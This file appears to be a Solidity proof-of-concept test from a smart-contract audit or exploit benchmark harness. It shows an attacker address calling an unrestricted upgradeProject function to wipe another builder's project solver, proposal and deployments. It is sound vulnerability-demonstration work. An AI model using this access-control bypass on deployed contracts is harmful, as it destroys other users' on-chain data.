// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L03_r1 is ExhibitHarness {
    address internal constant BUILDER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function _createDeployment() internal returns (bytes32 pid, bytes32 reqId) {
        vm.prank(BUILDER);
        reqId = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64ProposalData", "https://server.example"
        );
        pid = projectId;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        (bytes32 pid, bytes32 reqId) = _createDeployment();
        require(reqId != bytes32(0), "deployment request not created");

        // sanity: project exists with deployment data
        (address solverBefore, bytes32 proposalBefore, bytes32[] memory depsBefore) =
            blueprint.getProjectInfo(pid);
        require(depsBefore.length == 1, "deployment list not populated");

        // attacker resets the project via unrestricted upgradeProject
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (address solverAfter, bytes32 proposalAfter, bytes32[] memory depsAfter) =
            blueprint.getProjectInfo(pid);
        assertEq(solverAfter, address(0), "solver not reset");
        assertEq(proposalAfter, bytes32(0), "proposal not reset");
        assertEq(depsAfter.length, 0, "deployment list not reset");
    }
}
